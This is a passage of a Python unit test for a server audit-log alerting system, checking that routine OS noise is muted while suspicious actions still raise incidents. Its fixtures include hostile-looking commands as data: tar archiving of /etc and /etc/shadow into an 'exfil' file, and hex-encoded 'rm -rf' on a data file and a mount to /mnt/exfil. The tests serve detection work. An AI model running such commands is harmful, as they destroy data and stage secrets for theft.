                        # Exact #INC-6932 / #INC-6931 reproduction: non-interactive tty=(none) /var/log stdout stream
                        "serial": 147610, "epoch": ts + 0.2, "key": "archive_staging",
                        "auid": "0", "username": "root", "comm": "tar", "exe": "/usr/bin/tar",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:147610): tty=(none) ses=1331 auid=0 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={varlog_stream_hex}',
                    },
                ],
                "file_changes": [],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Expected 0 incidents for rate_limited/tar -df/varlog stream, got {self._fetch_open_incidents(14)}")

            # Server 15: genuine threats (interactive tty=pts0 tar -cf - /var/log, cron tar -cf - /etc/shadow, tar -czf exfil) -> ALL 3 fire CRITICAL
            app_module._check_unified_fim(15, {
                "audit_events": [
                    {
                        "serial": 147701, "epoch": ts, "key": "archive_staging",
                        "auid": "0", "username": "root", "comm": "tar", "exe": "/usr/bin/tar",
                        "line": f'type=SYSCALL msg=audit({ts:.3f}:147701): tty=pts0 ses=101 auid=0 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={varlog_stream_hex}',
                    },
                    {
                        "serial": 147702, "epoch": ts + 0.1, "key": "archive_staging",
                        "auid": "0", "username": "root", "comm": "tar", "exe": "/usr/bin/tar",
                        "line": f'type=SYSCALL msg=audit({ts+0.1:.3f}:147702): tty=(none) ses=102 auid=0 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={tar_etc_cron_hex}',
                    },
                    {
                        "serial": 147703, "epoch": ts + 0.2, "key": "archive_staging",
                        "auid": "1002", "username": "mannan", "comm": "tar", "exe": "/usr/bin/tar",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:147703): tty=pts1 ses=103 auid=1002 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={tar_exfil_hex}',
                    },
                ],
                "file_changes": [],
            })

        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 3, f"Expected all 3 suspicious tar invocations to still alert CRITICAL, got {incs_15}")

        # Verify historical cleanup closes #9015, #6932, #6931 while keeping real /etc tar #6999 OPEN
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO incidents (id, title, severity, description, status, assigned_to, server_id, dedup_key, occurrences)
                    VALUES
                    (9015, 'Archive Staging Alert by sateesh.j', 'critical',
                     'Detection Rule [Kernel Audit]: archive_staging event triggered by user ''sateesh.j'' (AUID: 0).',
                     'open', 'Unassigned', 14, '14:AUDIT_ARCHIVE_STAGING', 1),
                    (6932, 'Archive Staging (tar -cf - /var/log/kern.log.3.gz /var/log/kern.log.4.gz /var...) by root', 'critical',
                     'Detection Rule [Kernel Audit]: archive_staging event triggered by user ''root'' (effective: ''root'', AUID: 0) executed `tar -cf - /var/log/kern.log.3.gz /var/log` (/usr/bin/tar).',
                     'open', 'Unassigned', 14, '14:AUDIT_ARCHIVE_STAGING_LOG', 5),
                    (6999, 'Archive Staging (tar -czf /tmp/exfil.tar.gz /etc) by mannan', 'critical',
                     'Detection Rule [Kernel Audit]: archive_staging event triggered by user ''mannan'' (effective: ''mannan'', AUID: 1002) executed `tar -czf /tmp/exfil.tar.gz /etc` (/usr/bin/tar).',
                     'open', 'Unassigned', 14, '14:AUDIT_ARCHIVE_STAGING_EXFIL', 1);
                    """
                )
        db.init_db()
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT id, status FROM incidents WHERE id IN (9015, 6932, 6999) ORDER BY id;")
                statuses = {r["id"]: r["status"] for r in cur.fetchall()}
        self.assertEqual(statuses.get(9015), "closed")
        self.assertEqual(statuses.get(6932), "closed")
        self.assertEqual(statuses.get(6999), "open")

    def test_t11_os_defaults_hex_postgres_java_log4j_pager_snap_fusermount_and_real_human_alerts(self):
        """T11: Mute verified OS/service defaults (hex postgres DATA_MOD, Log4j DELETE, less, snap desktop, fusermount3, sshd non-.ssh) while preserving human/attack alerts."""
        ts = time.time()
        pg_del_hex = "2F7573722F6C69622F706F737467726573716C2F31322F62696E2F706F737467726573202864656C6574656429"
        snap_rm_hex = "726D002D7266002F686F6D652F627265616B676C6173732F736E61702F736E6170642D6465736B746F702D696E746567726174696F6E2F636F6D6D6F6E2F2E63616368652F"
        rm_data_hex = "726D002D7266002F646174612F696D706F7274616E742E73716C"
        mount_hex = "6D6F756E74002D740065787434002F6465762F73646231002F6D6E742F657866696C"

        with patch.object(app_module, "_is_rule_enabled", return_value=True), \
             patch.object(app_module.db, "is_server_in_maintenance", return_value=False):
            # Server 14: all benign OS/daemon noise -> 0 open incidents
            app_module._check_unified_fim(14, {
                "os": "Ubuntu 22.04",
                "audit_events": [
                    {
                        "serial": 2101, "epoch": ts, "key": "data_mod",
                        "auid": "1000", "username": "ubuntu", "comm": "postgres", "exe": pg_del_hex, "path": "/data/pgsql/12/data/base/1",
                        "line": f'type=SYSCALL msg=audit({ts:.3f}:2101): tty=(none) auid=1000 comm="postgres" exe={pg_del_hex} key="data_mod" type=PATH msg=audit({ts:.3f}:2101): name="/data/pgsql/12/data/base/1"',
                    },
                    {
                        "serial": 2102, "epoch": ts + 0.1, "key": "delete",
                        "auid": "1001", "username": "ubuntu", "comm": "Log4j2-TF-2-Rol", "exe": "/usr/lib/jvm/java-21-openjdk-arm64/bin/java", "path": "D:/Application/logs/app.log.gz",
                        "line": f'type=SYSCALL msg=audit({ts+0.1:.3f}:2102): tty=(none) auid=1001 comm="Log4j2-TF-2-Rol" exe="/usr/lib/jvm/java-21-openjdk-arm64/bin/java" key="delete" type=PATH msg=audit({ts+0.1:.3f}:2102): name="D:/Application/logs/app.log.gz"',
                    },
                    {
                        "serial": 2103, "epoch": ts + 0.2, "key": "delete",
                        "auid": "1002", "username": "mannan", "comm": "less", "exe": "/usr/bin/less", "path": "/root/",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:2103): tty=pts0 auid=1002 comm="less" exe="/usr/bin/less" key="delete" type=PATH msg=audit({ts+0.2:.3f}:2103): name="/root/"',
                    },
                    {
                        "serial": 2104, "epoch": ts + 0.3, "key": "perm_mod",
                        "auid": "1002", "username": "mannan", "comm": "less", "exe": "/usr/bin/less", "path": "(null)",
                        "line": f'type=SYSCALL msg=audit({ts+0.3:.3f}:2104): tty=pts0 auid=1002 comm="less" exe="/usr/bin/less" key="perm_mod" type=PATH msg=audit({ts+0.3:.3f}:2104): name="(null)"',
                    },
                    {
                        "serial": 2105, "epoch": ts + 0.4, "key": "perm_mod",
                        "auid": "1001", "username": "ubuntu", "comm": "chmod", "exe": "/usr/bin/chmod", "path": "/home/breakglass/snap/snapd-desktop-integration/391/.config",
                        "line": f'type=SYSCALL msg=audit({ts+0.4:.3f}:2105): auid=1001 comm="chmod" exe="/usr/bin/chmod" key="perm_mod" type=PATH msg=audit({ts+0.4:.3f}:2105): name="/home/breakglass/snap/snapd-desktop-integration/391/.config"',
                    },
                    {
                        "serial": 2106, "epoch": ts + 0.5, "key": "delete",
                        "auid": "1001", "username": "ubuntu", "comm": "rm", "exe": "/usr/bin/rm", "path": "/home/breakglass/snap/snapd-desktop-integration/common/.cache/",
                        "line": f'type=SYSCALL msg=audit({ts+0.5:.3f}:2106): auid=1001 comm="rm" exe="/usr/bin/rm" key="delete" proctitle={snap_rm_hex} type=PATH msg=audit({ts+0.5:.3f}:2106): name="/home/breakglass/snap/snapd-desktop-integration/common/.cache/"',
                    },
                    {
                        "serial": 2107, "epoch": ts + 0.6, "key": "mounts",
                        "auid": "1742601324", "username": "vinay.s", "comm": "fusermount3", "exe": "/usr/bin/fusermount3", "path": ".",
                        "line": f'type=SYSCALL msg=audit({ts+0.6:.3f}:2107): auid=1742601324 comm="fusermount3" exe="/usr/bin/fusermount3" key="mounts" type=PATH msg=audit({ts+0.6:.3f}:2107): name="."',
                    },
                    {
                        "serial": 2108, "epoch": ts + 0.7, "key": "home_mod",
                        "auid": "1742601112", "username": "govind.b", "comm": "sshd", "exe": "/usr/sbin/sshd", "path": "/home/govind.b/",
                        "line": f'type=SYSCALL msg=audit({ts+0.7:.3f}:2108): auid=1742601112 comm="sshd" exe="/usr/sbin/sshd" key="home_mod" type=PATH msg=audit({ts+0.7:.3f}:2108): name="/home/govind.b/"',
                    },
                ],
                "file_changes": [],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Expected 0 OS noise incidents on Server 14, got {self._fetch_open_incidents(14)}")

            # Server 15: real human actions MUST still alert (human rm in /data, .ssh/authorized_keys tamper, privileged mount)
            app_module._check_unified_fim(15, {
                "os": "Ubuntu 22.04",
                "audit_events": [
                    {
                        "serial": 2201, "epoch": ts, "key": "delete",
                        "auid": "1002", "username": "mannan", "comm": "rm", "exe": "/usr/bin/rm", "path": "/data/important.sql",
                        "line": f'type=SYSCALL msg=audit({ts:.3f}:2201): tty=pts0 auid=1002 comm="rm" exe="/usr/bin/rm" key="delete" proctitle={rm_data_hex} type=PATH msg=audit({ts:.3f}:2201): name="/data/important.sql"',
                    },
                    {
                        "serial": 2202, "epoch": ts + 0.1, "key": "home_mod",
                        "auid": "1002", "username": "prajwal.s", "comm": "sh", "exe": "/usr/bin/dash", "path": "/home/prajwal.s/.ssh/authorized_keys",
                        "line": f'type=SYSCALL msg=audit({ts+0.1:.3f}:2202): tty=pts0 auid=1002 comm="sh" exe="/usr/bin/dash" key="home_mod" type=PATH msg=audit({ts+0.1:.3f}:2202): name="/home/prajwal.s/.ssh/authorized_keys"',
                    },
                    {
                        "serial": 2203, "epoch": ts + 0.2, "key": "mounts",
                        "auid": "1002", "username": "mannan", "comm": "mount", "exe": "/bin/mount", "path": "/mnt/exfil",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:2203): tty=pts0 auid=1002 comm="mount" exe="/bin/mount" key="mounts" proctitle={mount_hex} type=PATH msg=audit({ts+0.2:.3f}:2203): name="/mnt/exfil"',
                    },
                ],
                "file_changes": [],
            })

        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 3, f"Expected all 3 human actions to alert, got {incs_15}")

        # Verify historical cleanup migration closes OS noise while preserving real human incidents
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO incidents (id, title, severity, description, status, assigned_to, server_id, dedup_key, occurrences)
                    VALUES
                    (9101, 'Data Mod Alert by ubuntu', 'warning',
                     'Detection Rule [Kernel Audit]: data_mod event triggered by user ''ubuntu'' (AUID: 1000) using ''postgres'' (2F7573722F6C69622F706F737467726573716C2F31322F62696E2F706F737467726573202864656C6574656429)',
                     'open', 'Unassigned', 14, '14:AUDIT_DATA_MOD', 12787),
                    (9102, 'Delete Alert by ubuntu', 'warning',
                     'Detection Rule [Kernel Audit]: delete event triggered by user ''ubuntu'' (AUID: 1001) using ''Log4j2-TF-2-Rol'' (/usr/lib/jvm/java-21-openjdk-arm64/bin/java) on file ''D:/Application/lo''',
                     'open', 'Unassigned', 14, '14:AUDIT_DELETE', 957),
                    (9103, 'Delete Alert by mannan', 'warning',
                     'Detection Rule [Kernel Audit]: delete event triggered by user ''mannan'' (AUID: 1002) using ''less'' (/usr/bin/less) on file ''/root/''.',
                     'open', 'Unassigned', 14, '14:AUDIT_DELETE_LESS', 46),
                    (9104, 'Mounts Alert by vinay.s', 'warning',
                     'Detection Rule [Kernel Audit]: mounts event triggered by user ''vinay.s'' (AUID: 1742601324) using ''fusermount3'' (/usr/bin/fusermount3) on file ''.''.',
                     'open', 'Unassigned', 14, '14:AUDIT_MOUNTS', 58),
                    (9105, 'New Port Opened Alert', 'info',
                     'Port 60802/udp opened by process java (User: sateesh.j)',
                     'open', 'Unassigned', 14, '14:NEW_PORT_OPENED:port_60802', 1),
                    (9199, 'Delete Alert by mannan', 'warning',
                     'Detection Rule [Kernel Audit]: delete event triggered by user ''mannan'' (AUID: 1002) using ''rm'' (/usr/bin/rm) on file ''/data/important.sql''.',
                     'open', 'Unassigned', 15, '15:AUDIT_DELETE_REAL', 1);
                    """
                )
        db.init_db()
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT id, status FROM incidents WHERE id BETWEEN 9101 AND 9199 ORDER BY id;")
                statuses = {r["id"]: r["status"] for r in cur.fetchall()}
        for closed_id in (9101, 9102, 9103, 9104, 9105):
            self.assertEqual(statuses.get(closed_id), "closed", f"Expected noise incident #{closed_id} to close cleanly")
        self.assertEqual(statuses.get(9199), "open")


if __name__ == "__main__":
    unittest.main()
